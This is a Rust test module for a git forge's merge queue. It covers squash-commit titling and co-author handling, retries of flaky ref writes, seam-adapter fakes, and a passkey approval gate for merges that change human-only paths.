    use super::*;
    use sha2::Digest;

    thread_local! {
        static HUMAN_ONLY_CHECKS: std::cell::Cell<usize> = const { std::cell::Cell::new(0) };
    }

    pub(super) fn note_human_only_check() {
        HUMAN_ONLY_CHECKS.with(|c| c.set(c.get() + 1));
    }

    fn human_only_checks() -> usize {
        HUMAN_ONLY_CHECKS.with(|c| c.get())
    }

    fn close(a: f64, b: f64) {
        assert!((a - b).abs() < 1e-9, "{a} != {b}");
    }

    /// A when-green request's mark as (commit it was read from, count), for assertions.
    fn when_green_mark(w: &WhenGreen) -> Option<(&str, i64)> {
        w.seen.as_ref().map(|m| (m.sha.as_str(), m.seen))
    }

    #[test]
    fn a_squash_is_titled_by_its_last_commit_and_leaves_out_what_main_has() {
        // mf-cu4: a branch carrying a copy of a commit main already has (by content) lists it no more.
        let d = tempfile::tempdir().unwrap();
        let w = d.path();
        let g = |args: &[&str]| {
            let o = std::process::Command::new("git").arg("-C").arg(w).args(["-c", "user.name=t", "-c", "user.email=t@t"]).args(args).output().unwrap();
            assert!(o.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&o.stderr));
            String::from_utf8_lossy(&o.stdout).trim().to_string()
        };
        g(&["init", "-q", "-b", "main"]);
        std::fs::write(w.join("a"), "a").unwrap();
        g(&["add", "-A"]);
        g(&["commit", "-q", "-m", "base"]);
        g(&["checkout", "-q", "-b", "topic"]);
        std::fs::write(w.join("x"), "x").unwrap();
        g(&["add", "-A"]);
        g(&["commit", "-q", "-m", "already landed elsewhere"]);
        let x = g(&["rev-parse", "HEAD"]);
        std::fs::write(w.join("y"), "y").unwrap();
        g(&["add", "-A"]);
        g(&["commit", "-q", "-m", "first of its own", "-m", "Its body."]);
        std::fs::write(w.join("z"), "z").unwrap();
        g(&["add", "-A"]);
        g(&["commit", "-q", "-m", "what it ended as"]);
        let head = g(&["rev-parse", "HEAD"]);
        g(&["checkout", "-q", "main"]);
        g(&["cherry-pick", &x]);
        let main = g(&["rev-parse", "HEAD"]);
        let repo = w.join(".git");
        let cand = squash(&repo, &head, &main, Some(&main), None, &[], None).unwrap().unwrap();
        let msg = g(&["log", "-1", "--format=%B", &cand]);
        assert!(msg.starts_with("what it ended as\n"), "titled by its last commit: {msg}");
        assert!(msg.contains("first of its own") && msg.contains("Its body."), "{msg}");
        assert!(!msg.contains("already landed elsewhere"), "main has that one: {msg}");
        assert!(msg.contains("2 commits"), "{msg}");
    }

    use crate::testfx::fx;


    #[test]
    fn squash_title_picks_first_or_last_and_leaves_the_body_unchanged() {
        let after_title = |msg: &str| -> String {
            let (_, rest) = msg.split_once('\n').unwrap_or_else(|| panic!("no title line: {msg:?}"));
            rest.to_string()
        };
        let run = |title: &str, author: Option<&str>| -> (String, String) {
            let f = fx();
            let mut conf = format!("squash_title = \"{title}\"\n");
            if let Some(a) = author {
                conf.push_str(&format!("commit_author = \"{a}\"\n"));
            }
            f.commit_file("main", Some("main"), crate::repoconf::PATH, &conf);
            // main already has this commit by content; it is not a commit the branch brings.
            let shared = commit_as_author(
                &f, "agent/topic", Some("main"), "landed", "Shared.\n",
                "Ada", "ada@example.invalid", "already on main\n\nShared.",
            );
            f.git(&["checkout", "-q", "main"]);
            f.git(&["cherry-pick", &shared]);
            f.publish("main");
            f.git(&["checkout", "-q", "agent/topic"]);
            commit_as_author(
                &f, "agent/topic", None, "first", "First body.\n\nMore first.\n",
                "Ada", "ada@example.invalid", "first own title\n\nFirst body.\n\nMore first.",
            );
            let head = commit_as_author(
                &f, "agent/topic", None, "second", "Second body.\n\nFixes: #7\n",
                "Bob", "bob@example.invalid", "last own title\n\nSecond body.\n\nFixes: #7",
            );
            let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
            let cand = squash(&f.bare, &head, &main, Some(&main), None, &[], None).unwrap().unwrap();
            let msg = bare_git(&f, &["log", "-1", "--format=%B", &cand]);
            let who = bare_git(&f, &["log", "-1", "--format=%an|%ae|%cn|%ce", &cand]);
            (msg, who)
        };
        let (first, first_who) = run("first", None);
        assert!(first.starts_with("first own title\n"), "first commit brought titles it: {first}");
        assert!(first.contains("First body.") && first.contains("More first.") && first.contains("Second body.") && first.contains("Fixes: #7"), "{first}");
        assert!(!first.contains("already on main"), "main's copy is left out: {first}");
        assert_eq!(first_who, "Ada|ada@example.invalid|microforge|mf@localhost");
        let (last, _) = run("last", None);
        assert!(last.starts_with("last own title\n"), "last commit titles it: {last}");
        assert_eq!(after_title(&first), after_title(&last), "the body is the same whichever title is picked");

        let ca = "Configured Person <configured@example.com>";
        let (first_ca, first_ca_who) = run("first", Some(ca));
        assert!(first_ca.starts_with("first own title\n"), "{first_ca}");
        let (last_ca, _) = run("last", Some(ca));
        assert!(last_ca.starts_with("last own title\n"), "{last_ca}");
        assert_eq!(after_title(&first_ca), after_title(&last_ca), "the body is the same with commit_author");
        assert_eq!(first_ca_who, "Configured Person|configured@example.com|Configured Person|configured@example.com");
        assert!(first_ca.contains("First body.") && first_ca.contains("Second body."), "{first_ca}");
    }

    #[test]
    fn squash_title_on_a_stacked_branch_uses_only_the_commits_it_brings() {
        let run = |title: &str| -> String {
            let f = fx();
            f.commit_file("main", Some("main"), crate::repoconf::PATH, &format!("squash_title = \"{title}\"\n"));
            commit_as_author(&f, "agent/lower", Some("main"), "lower-a", "Lower A body.\n", "Ada", "ada@example.invalid", "lower first\n\nLower A body.");
            let lower_head = commit_as_author(&f, "agent/lower", None, "lower-b", "Lower B body.\n", "Ada", "ada@example.invalid", "lower last\n\nLower B body.");
            commit_as_author(&f, "agent/upper", Some(&lower_head), "upper-a", "Upper A body.\n", "Ada", "ada@example.invalid", "upper first\n\nUpper A body.");
            let upper_head = commit_as_author(&f, "agent/upper", None, "upper-b", "Upper B body.\n", "Ada", "ada@example.invalid", "upper last\n\nUpper B body.");
            let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
            let cand = squash(&f.bare, &upper_head, &main, Some(&main), Some(&lower_head), &[], None).unwrap().unwrap();
            bare_git(&f, &["log", "-1", "--format=%B", &cand])
        };
        let first = run("first");
        assert!(first.starts_with("upper first\n"), "its own first commit: {first}");
        assert!(first.contains("Upper A body.") && first.contains("Upper B body."), "{first}");
        assert!(!first.contains("lower first") && !first.contains("Lower A body."), "lower's commits stay out: {first}");
        let last = run("last");
        assert!(last.starts_with("upper last\n"), "{last}");
        assert!(!last.contains("lower first") && !last.contains("Lower A body."), "{last}");
    }

    #[test]
    fn squash_title_on_a_stacked_branch_that_merged_main_leaves_out_main_commits_and_coauthors() {
        for title in ["first", "last"] {
            for author in [None, Some("Configured Person <configured@example.com>")] {
                let f = fx();
                let mut conf = format!("squash_title = \"{title}\"\n");
                if let Some(a) = author {
                    conf.push_str(&format!("commit_author = \"{a}\"\n"));
                }
                f.commit_file("main", Some("main"), crate::repoconf::PATH, &conf);
                commit_as_author(&f, "agent/lower", Some("main"), "lower-a", "Lower body.\n", "Lower Author", "lower@example.invalid", "lower title\n\nLower body.");
                let lower_head = git::resolve(&f.bare, "refs/heads/agent/lower").unwrap().unwrap();
                let _main_new = commit_as_author(&f, "main", Some("main"), "main-new", "Main body.\n", "Main Author", "main@example.invalid", "main new title\n\nMain body.");
                commit_as_author(&f, "agent/upper", Some(&lower_head), "upper-one", "Upper one body.\n", "Ada", "ada@example.invalid", "upper first\n\nUpper one body.");
                f.git(&["merge", "--no-ff", "-m", "merge main into upper", "main"]);
                f.publish("agent/upper");
                let head = commit_as_author(&f, "agent/upper", None, "upper-two", "Upper two body.\n", "Bob", "bob@example.invalid", "upper last\n\nUpper two body.");
                let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
                let cand = squash(&f.bare, &head, &main, Some(&main), Some(&lower_head), &[], None).unwrap().unwrap();
                let msg = bare_git(&f, &["log", "-1", "--format=%B", &cand]);
                let who = bare_git(&f, &["log", "-1", "--format=%an|%ae", &cand]);
                let want = if title == "first" { "upper first" } else { "upper last" };
                assert!(msg.starts_with(&format!("{want}\n")), "title {title}, author {author:?}: {msg}");
                assert!(msg.contains("Upper one body.") && msg.contains("Upper two body."), "{msg}");
                assert!(!msg.contains("main new title") && !msg.contains("Main body."), "main's merged commit is not the branch's: {msg}");
                assert!(!msg.contains("Main Author") && !msg.contains("main@example.invalid"), "main's author is not a co-author: {msg}");
                assert!(!msg.contains("lower title") && !msg.contains("Lower body."), "lower's commits stay out: {msg}");
                if author.is_none() {
                    assert_eq!(who, "Ada|ada@example.invalid", "{msg}");
                    assert!(msg.contains("Co-authored-by: Bob <bob@example.invalid>"), "{msg}");
                    assert!(!msg.contains("Co-authored-by: Ada"), "{msg}");
                } else {
                    assert_eq!(who, "Configured Person|configured@example.com", "{msg}");
                    assert!(msg.contains("Ada <ada@example.invalid>") && msg.contains("Bob <bob@example.invalid>"), "{msg}");
                }
            }
        }
    }

    #[test]
    fn squash_title_on_a_stacked_branch_skips_a_part_already_landed_on_main() {
        for title in ["first", "last"] {
            for author in [None, Some("Configured Person <configured@example.com>")] {
                let f = fx();
                let mut conf = format!("squash_title = \"{title}\"\n");
                if let Some(a) = author {
                    conf.push_str(&format!("commit_author = \"{a}\"\n"));
                }
                f.commit_file("main", Some("main"), crate::repoconf::PATH, &conf);
                commit_as_author(&f, "agent/lower", Some("main"), "lower-a", "Lower body.\n", "Lower Author", "lower@example.invalid", "lower title\n\nLower body.");
                let lower_head = git::resolve(&f.bare, "refs/heads/agent/lower").unwrap().unwrap();
                let _landed = commit_as_author(&f, "main", Some("main"), "landed", "Landed body.\n", "Landed Author", "landed@example.invalid", "landed title\n\nLanded body.");
                commit_as_author(&f, "agent/upper", Some(&lower_head), "landed", "Landed body.\n", "Copy Author", "copy@example.invalid", "copy title\n\nCopy body.");
                let head = commit_as_author(&f, "agent/upper", None, "own", "Own body.\n", "Bob", "bob@example.invalid", "own title\n\nOwn body.");
                let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
                let cand = squash(&f.bare, &head, &main, Some(&main), Some(&lower_head), &[], None).unwrap().unwrap();
                let msg = bare_git(&f, &["log", "-1", "--format=%B", &cand]);
                let who = bare_git(&f, &["log", "-1", "--format=%an|%ae", &cand]);
                assert!(msg.starts_with("own title\n"), "title {title}, author {author:?}: {msg}");
                assert!(msg.contains("Own body."), "{msg}");
                assert!(!msg.contains("copy title") && !msg.contains("Copy body.") && !msg.contains("Landed body."), "the landed part is left out: {msg}");
                assert!(!msg.contains("Copy Author") && !msg.contains("copy@example.invalid") && !msg.contains("Landed Author") && !msg.contains("landed@example.invalid"), "the landed author is not a co-author: {msg}");
                if author.is_none() {
                    assert_eq!(who, "Bob|bob@example.invalid", "{msg}");
                    assert!(!msg.contains("Co-authored-by"), "{msg}");
                } else {
                    assert_eq!(who, "Configured Person|configured@example.com", "{msg}");
                    assert!(msg.contains("Bob <bob@example.invalid>"), "{msg}");
                }
            }
        }
    }

    #[test]
    fn squash_title_first_skips_an_empty_first_subject() {
        for title in ["first", "last"] {
            for author in [None, Some("Configured Person <configured@example.com>")] {
                let f = fx();
                let mut conf = format!("squash_title = \"{title}\"\n");
                if let Some(a) = author {
                    conf.push_str(&format!("commit_author = \"{a}\"\n"));
                }
                f.commit_file("main", Some("main"), crate::repoconf::PATH, &conf);
                f.git(&["checkout", "-q", "-B", "agent/empty", "main"]);
                let path = f.d.path().join("w").join("first-empty");
                std::fs::create_dir_all(path.parent().unwrap()).unwrap();
                std::fs::write(path, "empty first\n").unwrap();
                f.git(&["add", "-A"]);
                f.git(&["commit", "-q", "--allow-empty-message", "-m", ""]);
                f.publish("agent/empty");
                commit_as_author(&f, "agent/empty", None, "second", "Second body.\n", "Ada", "ada@example.invalid", "next title\n\nSecond body.");
                let head = commit_as_author(&f, "agent/empty", None, "third", "Third body.\n", "Bob", "bob@example.invalid", "last title\n\nThird body.");
                let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
                let cand = squash(&f.bare, &head, &main, Some(&main), None, &[], None).unwrap().unwrap();
                let msg = bare_git(&f, &["log", "-1", "--format=%B", &cand]);
                let want = if title == "first" { "next title" } else { "last title" };
                assert!(msg.starts_with(&format!("{want}\n")), "title {title}, author {author:?}: {msg}");
                assert!(msg.contains("Second body.") && msg.contains("Third body."), "{msg}");
            }
        }
    }

    #[test]
    fn squash_title_when_below_and_main_leave_nothing_uses_the_empty_fallback() {
        for title in ["first", "last"] {
            for author in [None, Some("Configured Person <configured@example.com>")] {
                let f = fx();
                let mut conf = format!("squash_title = \"{title}\"\n");
                if let Some(a) = author {
                    conf.push_str(&format!("commit_author = \"{a}\"\n"));
                }
                f.commit_file("main", Some("main"), crate::repoconf::PATH, &conf);
                commit_as_author(&f, "agent/lower", Some("main"), "lower-a", "Lower body.\n", "Lower Author", "lower@example.invalid", "lower title\n\nLower body.");
                let lower_head = git::resolve(&f.bare, "refs/heads/agent/lower").unwrap().unwrap();
                commit_as_author(&f, "main", Some("main"), "main-new", "Main body.\n", "Main Author", "main@example.invalid", "main new title\n\nMain body.");
                f.git(&["checkout", "-q", "-B", "agent/upper", &lower_head]);
                f.git(&["merge", "--no-ff", "-m", "merge main into upper", "main"]);
                let head = f.publish("agent/upper");
                let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
                let cand = squash(&f.bare, &head, &main, Some(&main), Some(&lower_head), &[], None).unwrap().unwrap();
                let msg = bare_git(&f, &["log", "-1", "--format=%B", &cand]);
                assert_eq!(msg, format!("merge {}", &head[..12]), "title {title}, author {author:?}: {msg}");
            }
        }
    }

    #[test]
    fn squash_title_on_a_one_commit_branch_is_the_same_with_first_or_last() {
        let run = |title: &str, author: Option<&str>| -> String {
            let f = fx();
            let mut conf = format!("squash_title = \"{title}\"\n");
            if let Some(a) = author {
                conf.push_str(&format!("commit_author = \"{a}\"\n"));
            }
            f.commit_file("main", Some("main"), crate::repoconf::PATH, &conf);
            let head = commit_as_author(&f, "agent/one", Some("main"), "only", "Only body.\n", "Ada", "ada@example.invalid", "only title\n\nOnly body.");
            let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
            let cand = squash(&f.bare, &head, &main, Some(&main), None, &[], None).unwrap().unwrap();
            bare_git(&f, &["log", "-1", "--format=%B", &cand])
        };
        for author in [None, Some("Configured Person <configured@example.com>")] {
            let first = run("first", author);
            let last = run("last", author);
            assert_eq!(first, last, "one commit has one title");
            assert!(first.starts_with("only title\n"), "{first}");
            assert!(first.contains("Only body."), "{first}");
        }
    }

    /// The queue's helpers on the shared fixture.
    trait Queue {
        fn queue(&self, branch: &str);
        /// Queues a branch past every check `add` makes (its own CI, the passkey hold): for the
        /// tests of the checks that come after, at the merge.
        fn queue_unchecked(&self, branch: &str);
        fn entry(&self, branch: &str) -> Entry;
        fn spooled(&self, sha: &str) -> i64;
        /// main's own run passed ci/test, so a failed candidate's run is no failure main shares
        /// (mf-zy1d): the queue searches and drops as it did before holds.
        fn main_green(&self);
    }

    impl Queue for crate::testfx::Fx {
        fn queue(&self, branch: &str) {
            add(&self.forge, &self.owner, "r", &[branch.to_string()], true).unwrap();
        }
        fn queue_unchecked(&self, branch: &str) {
            let full = format!("refs/heads/{branch}");
            let sha = git::resolve(&self.bare, &full).unwrap().unwrap();
            let e = Entry { repo: "r".into(), git_ref: full, by: "alex".into(), on_behalf_of: None, added: crate::base::now(), state: "queued".into(), why: "waiting its turn".into(), sha: Some(sha.clone()), base: None, head: None, approved: Some(sha), retests: 0, died: 0, id: 0, first: false };
            insert(&db(&self.forge).unwrap(), &e).unwrap();
        }
        fn entry(&self, branch: &str) -> Entry {
            load(&self.forge).unwrap().into_iter().filter(|e| e.git_ref == format!("refs/heads/{branch}")).max_by_key(|e| e.id).unwrap()
        }
        fn spooled(&self, sha: &str) -> i64 {
            db(&self.forge).unwrap().query_row("SELECT COUNT(*) FROM spool WHERE sha = ?1 AND pushed_by = 'mf-queue'", [sha], |r| r.get(0)).unwrap()
        }
        fn main_green(&self) {
            let main = git::resolve(&self.bare, MAIN).unwrap().unwrap();
            self.note_on(&main, MAIN, "pass", 1, "2999-01-01T00:00:00Z");
        }
    }

    /// Run one queue step for repo "r" through the given seam adapters (in-memory fakes in tests).
    fn step_with_seams(f: &crate::testfx::Fx, refs: &dyn Refs, ci: &dyn CiResults) {
        let _g = FILE.lock().unwrap();
        let mut q = load(&f.forge).unwrap();
        let before = q.clone();
        let idx: Vec<usize> = q.iter().enumerate().filter(|(_, e)| e.open() && e.repo == "r").map(|(i, _)| i).collect();
        if idx.is_empty() {
            return;
        }
        step_repo(&f.forge, "r", refs, ci, &mut q, &idx).unwrap();
        let changed: Vec<&Entry> = q.iter().zip(before.iter()).filter(|(a, b)| a != b).map(|(a, _)| a).collect();
        if !changed.is_empty() {
            save_changed(&f.forge, &changed).unwrap();
        }
    }

    #[test]
    fn a_fake_refs_and_ci_adapter_drive_a_queue_drop() {
        use crate::ci_results::testing::MemoryCi;
        use crate::refs::testing::MemoryRefs;
        let f = fx();
        let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
        let head = f.commit("agent/fake", Some("main"), "fake");
        f.queue("agent/fake");
        let refs = MemoryRefs::new();
        refs.put(MAIN, &main);
        refs.put("refs/heads/agent/fake", &head);
        let ci = MemoryCi::new();
        step_with_seams(&f, &refs, &ci);
        let e = f.entry("agent/fake");
        let cand = e.sha.clone().unwrap();
        assert_eq!(e.state, "rebased", "{e:?}");
        assert!(refs.syncs.get() > 0, "the queue synced through the Refs adapter");
        assert!(ci.reads.get() > 0, "the queue read CI through the CiResults adapter");
        assert_eq!(refs.get(&cand_ref(&e)).as_deref(), Some(cand.as_str()), "the candidate ref lives through the fake");
        let n: CiNote = serde_json::from_value(serde_json::json!({
            "status": "fail", "run": 9, "sha": cand, "ref": "refs/heads/agent/fake",
            "started": "2999-01-01T00:00:00Z", "log": "mf ci log 9",
            "jobs": [{ "job": "ci/test", "runs_on": "rust", "status": "fail", "summary": "fake CI failed" }],
        }))
        .unwrap();
        ci.put(n);
        // main's own run passed the job, so the failure is the candidate's (mf-zy1d).
        let green: CiNote = serde_json::from_value(serde_json::json!({
            "status": "pass", "run": 8, "sha": main, "ref": MAIN, "started": "2999-01-01T00:00:00Z", "log": "mf ci log 8",
            "jobs": [{ "job": "ci/test", "runs_on": "rust", "status": "pass" }],
        }))
        .unwrap();
        ci.put(green);
        step_with_seams(&f, &refs, &ci);
        let e = f.entry("agent/fake");
        assert_eq!(e.state, "dropped", "{e:?}");
        assert!(e.why.contains("fake CI failed"), "{}", e.why);
        assert_eq!(refs.get(&cand_ref(&e)), None, "the drop removed the candidate through the fake");
        assert_eq!(refs.get("refs/heads/agent/fake").as_deref(), Some(head.as_str()), "the branch was left where it was");
    }

    /// A `Refs` whose next `fails` writes of a queue candidate ref fail, as git's update-ref does
    /// on a packed-refs.lock race with gc's pack-refs (mf-erva).
    struct FlakyRefs {
        refs: crate::refs::testing::MemoryRefs,
        fails: std::cell::Cell<u32>,
        tried: std::cell::Cell<u32>,
    }

    impl Refs for FlakyRefs {
        fn capabilities() -> crate::adapters::Capabilities {
            crate::refs::testing::MemoryRefs::capabilities()
        }
        fn resolve(&self, full_ref: &str) -> Result<Option<String>> {
            self.refs.resolve(full_ref)
        }
        fn swap(&self, full_ref: &str, new: Option<&str>, old: Option<&str>, msg: &str) -> Result<()> {
            if full_ref.starts_with("refs/mf/queue/") && new.is_some() {
                self.tried.set(self.tried.get() + 1);
                if self.fails.get() > 0 {
                    self.fails.set(self.fails.get() - 1);
                    anyhow::bail!("cannot lock ref '{full_ref}': Unable to create 'packed-refs.lock': File exists");
                }
            }
            self.refs.swap(full_ref, new, old, msg)
        }
        fn sync(&self) -> Result<()> {
            self.refs.sync()
        }
    }

    /// One queue step for repo "r" through `refs`, its error said on the first entry as `step` does.
    fn step_reporting(f: &crate::testfx::Fx, refs: &dyn Refs) -> Result<()> {
        let ci = crate::ci_results::testing::MemoryCi::new();
        let _g = FILE.lock().unwrap();
        let mut q = load(&f.forge).unwrap();
        let before = q.clone();
        let idx: Vec<usize> = q.iter().enumerate().filter(|(_, e)| e.open() && e.repo == "r").map(|(i, _)| i).collect();
        let res = step_repo(&f.forge, "r", refs, &ci, &mut q, &idx);
        if let Err(e) = &res {
            q[idx[0]].why = format!("{e:#}");
        }
        let changed: Vec<&Entry> = q.iter().zip(before.iter()).filter(|(a, b)| a != b).map(|(a, _)| a).collect();
        save_changed(&f.forge, &changed).unwrap();
        res
    }

    fn flaky_fixture(fails: u32) -> (crate::testfx::Fx, FlakyRefs) {
        let f = fx();
        let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
        // Two commits on main's branch point, so the candidate is a squash: a new commit only the
        // candidate ref keeps.
        f.commit("agent/flaky", Some("main"), "one");
        let head = f.commit("agent/flaky", None, "two");
        f.queue("agent/flaky");
        let refs = FlakyRefs { refs: crate::refs::testing::MemoryRefs::new(), fails: fails.into(), tried: 0.into() };
        refs.refs.put(MAIN, &main);
        refs.refs.put("refs/heads/agent/flaky", &head);
        (f, refs)
    }

    #[test]
    fn a_candidate_refs_failed_write_is_tried_again_and_the_ref_is_set() {
        // mf-erva: set_ref ignored update-ref's error, so a tested candidate could stand with no
        // ref and be pruned before it landed. A failed write is tried again.
        let (f, refs) = flaky_fixture(1);
        step_reporting(&f, &refs).unwrap();
        let e = f.entry("agent/flaky");
        let cand = e.sha.clone().unwrap();
        assert_eq!(e.state, "rebased", "{e:?}");
        assert_eq!(refs.tried.get(), 2, "the write was tried again after the failure");
        assert_eq!(refs.refs.get(&cand_ref(&e)).as_deref(), Some(cand.as_str()), "the candidate has its ref");
    }

    #[test]
    fn a_candidate_ref_that_cannot_be_written_fails_the_step_and_leaves_no_unreferenced_candidate() {
        // mf-erva: tries are bounded; when every one fails the step says so on the entry, and the
        // entry is not left holding a candidate nothing refers to. The next step builds it again.
        let (f, refs) = flaky_fixture(REF_TRIES);
        let err = step_reporting(&f, &refs).unwrap_err();
        assert_eq!(refs.tried.get(), REF_TRIES, "bounded");
        assert!(format!("{err:#}").contains("packed-refs.lock"), "{err:#}");
        let e = f.entry("agent/flaky");
        assert_ne!(e.state, "rebased", "no candidate without its ref: {e:?}");
        assert!(e.why.contains("failed 3 times") && e.why.contains("packed-refs.lock"), "the step is reported on the entry: {}", e.why);
        // git recovers: the next step builds the candidate and sets its ref.
        step_reporting(&f, &refs).unwrap();
        let e = f.entry("agent/flaky");
        assert_eq!(e.state, "rebased", "{e:?}");
        assert_eq!(refs.refs.get(&cand_ref(&e)), e.sha);
    }

    #[test]
    fn a_plain_fake_refs_adapter_drives_the_queue_and_its_config_lists_the_lost_checks() {
        use crate::adapters::{AdapterSpec, Catalog, RepoAdaptersConfig, resolve};
        use crate::ci_results::testing::MemoryCi;
        use crate::refs::testing::PlainRefs;
        let f = fx();
        let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
        let head = f.commit("agent/plain", Some("main"), "plain");
        f.queue("agent/plain");
        let refs = PlainRefs::new();
        refs.put(MAIN, &main);
        refs.put("refs/heads/agent/plain", &head);
        let ci = MemoryCi::new();
        step_with_seams(&f, &refs, &ci);
        let e = f.entry("agent/plain");
        assert_eq!(e.state, "rebased", "{e:?}");
        assert_eq!(refs.get(&cand_ref(&e)).as_deref(), e.sha.as_deref(), "the plain fake drove the queue step");
        let mut catalog = Catalog::mf();
        catalog.refs = vec![AdapterSpec::new("plain", <PlainRefs as Refs>::capabilities())];
        let cfg = RepoAdaptersConfig { refs: Some("plain".into()), ..Default::default() };
        let r = resolve("r", &cfg, &catalog).unwrap();
        assert_eq!(r.losses, vec!["push-time branch scopes", "LFS pointer check at push", "only mf lands to main"]);
    }

    /// Run one queue step for repo "r" through all four seam adapters.
    fn step_with_queue_seams(f: &crate::testfx::Fx, refs: &dyn Refs, ci: &dyn CiResults, changes: &dyn ChangeRequests, approvals: &dyn Approvals) {
        let _g = FILE.lock().unwrap();
        let mut q = load(&f.forge).unwrap();
        let before = q.clone();
        let idx: Vec<usize> = q.iter().enumerate().filter(|(_, e)| e.open() && e.repo == "r").map(|(i, _)| i).collect();
        if idx.is_empty() {
            return;
        }
        let seams = QueueSeams { refs, ci, changes, approvals };
        step_repo_with(&f.forge, "r", &seams, &mut q, &idx).unwrap();
        let changed: Vec<&Entry> = q.iter().zip(before.iter()).filter(|(a, b)| a != b).map(|(a, _)| a).collect();
        if !changed.is_empty() {
            save_changed(&f.forge, &changed).unwrap();
        }
    }

    #[test]
    fn the_queue_checks_human_only_merges_through_the_approvals_adapter_and_lands_through_changes() {
        use crate::approvals::testing::MemoryApprovals;
        use crate::approvals::{Approval, Proof};
        use crate::change_requests::testing::MemoryChanges;
        let f = fx();
        let head = f.commit_file("agent/human", Some("main"), ".mf/policy.toml", "human_only = []\n");
        // Main moves on, so the queue lands a rebased candidate, which it puts the branch on.
        let main = f.commit_file("main", Some("main"), "other", "moved\n");
        f.note_on(&head, "refs/heads/agent/human", "pass", 41, "2999-01-01T00:00:00Z");
        f.queue_unchecked("agent/human");
        let refs = crate::refs::BareRefs::new(&f.bare);
        let ci = crate::ci_results::CiNotes::new(&f.forge, &f.bare);
        let changes = MemoryChanges::new();
        let approvals = MemoryApprovals::pending();
        step_with_queue_seams(&f, &refs, &ci, &changes, &approvals);
        let cand = f.entry("agent/human").sha.unwrap();
        f.note_on(&cand, &crate::merge_queue::cand_ref(&f.entry("agent/human")), "pass", 42, "2999-01-01T00:00:00Z");
        step_with_queue_seams(&f, &refs, &ci, &changes, &approvals);
        let e = f.entry("agent/human");
        assert_eq!(e.state, "dropped", "a human-only merge waits for the person's approval: {e:?}");
        assert!(e.why.contains("merge was refused") && e.why.contains("passkey"), "{}", e.why);
        assert_eq!(approvals.asks.borrow().len(), 1, "the queue asked the approvals adapter");
        assert!(approvals.asks.borrow()[0].text.contains("changing human-only paths"), "{:?}", approvals.asks.borrow());
        assert!(changes.landed.borrow().is_empty(), "nothing landed without approval");
        // The drop is shown where the branch now is, not where it was queued (mf-pg06.8).
        let now = git::resolve(&f.bare, "refs/heads/agent/human").unwrap().unwrap();
        assert_ne!(now, head, "it was rebased");
        assert_eq!(super::drops(&f.forge).iter().map(|d| d.head.clone()).collect::<Vec<_>>(), std::slice::from_ref(&now));
        let said = changes.said.borrow();
        assert_eq!(said.len(), 1, "the change request was told why it was dropped");
        assert!(said[0].0 == "refs/heads/agent/human" && said[0].1.contains("merge was refused"), "{said:?}");
        drop(said);
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap().unwrap(), main, "main did not move");

        approvals.set(Approval::Approved(Proof { id: "passkey-proof".into() }));
        f.queue_unchecked("agent/human");
        step_with_queue_seams(&f, &refs, &ci, &changes, &approvals);
        step_with_queue_seams(&f, &refs, &ci, &changes, &approvals);
        let e = f.entry("agent/human");
        assert_eq!(e.state, "merged", "the approved queue entry lands: {e:?}");
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap().unwrap(), now, "what lands is where the branch was put");
        let landed = changes.landed.borrow();
        assert_eq!(landed.len(), 1, "the change request was told it landed");
        assert_eq!((landed[0].0.as_str(), landed[0].1.as_str(), landed[0].2.as_str()), ("refs/heads/agent/human", now.as_str(), "alex"));
    }

    /// mf-01i.2: forge.merge's human-only check and review closing go through the seam traits,
    /// and the queue reaches the review/change/approval seams only through their traits.
    #[test]
    fn forge_merge_and_the_queue_reach_reviews_changes_and_approvals_through_their_traits() {
        let dir = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("src");
        let forge = std::fs::read_to_string(dir.join("forge.rs")).unwrap();
        let live_forge = forge.split("#[cfg(test)]\nmod tests").next().unwrap_or(&forge);
        for needle in ["passkeys::approval_for", "passkeys::approved_starting", "review::close", "review::for_commit"] {
            assert!(!live_forge.contains(needle), "forge.rs still reaches reviews/approvals directly: {needle}");
        }
        let mq = std::fs::read_to_string(dir.join("merge_queue.rs")).unwrap();
        let live_mq = mq.split("#[cfg(test)]\nmod tests").next().unwrap_or(&mq);
        for needle in ["passkeys::", "crate::review::"] {
            assert!(!live_mq.contains(needle), "merge_queue.rs still reaches reviews/approvals directly: {needle}");
        }
    }

    /// mf-01i.1: the queue resolves/swaps refs and reads/writes CI notes only through the seam
    /// traits (the non-test code is read from disk).
    #[test]
    fn merge_queue_reaches_refs_and_ci_only_through_the_seam_traits() {
        let src = std::fs::read_to_string(std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("src/merge_queue.rs")).unwrap();
        let live = src.split("#[cfg(test)]\nmod tests").next().unwrap_or(&src);
        for needle in ["git::resolve", "git::update_ref", "forge.ci_note", "forge.write_ci_note"] {
            assert!(!live.contains(needle), "merge_queue.rs still reaches its seams directly: {needle}");
        }
    }

    /// A stand-in wicket gateway: records each `send_message`'s arguments, as wake's own tests do.
    fn stuck_gateway() -> (String, std::sync::Arc<std::sync::Mutex<Vec<serde_json::Value>>>) {
        let server = tiny_http::Server::http("127.0.0.1:0").unwrap();
        let port = server.server_addr().to_ip().unwrap().port();
        let got = std::sync::Arc::new(std::sync::Mutex::new(vec![]));
        let g = got.clone();
        std::thread::spawn(move || {
            for mut req in server.incoming_requests() {
                let mut body = String::new();
                std::io::Read::read_to_string(req.as_reader(), &mut body).unwrap();
                let v: serde_json::Value = serde_json::from_str(&body).unwrap();
                let text = match v["params"]["name"].as_str() {
                    Some("send_message") => {
                        g.lock().unwrap().push(v["params"]["arguments"].clone());
                        "routed".to_string()
                    }
                    Some("principals") => serde_json::json!({ "principals": [] }).to_string(),
                    other => panic!("unexpected gateway tool {other:?}: {v}"),
                };
                let answer = serde_json::json!({ "jsonrpc": "2.0", "id": 1, "result": { "content": [{ "type": "text", "text": text }] } }).to_string();
                req.respond(tiny_http::Response::from_string(answer)).unwrap();
            }
        });
        (format!("http://127.0.0.1:{port}/mcp"), got)
    }

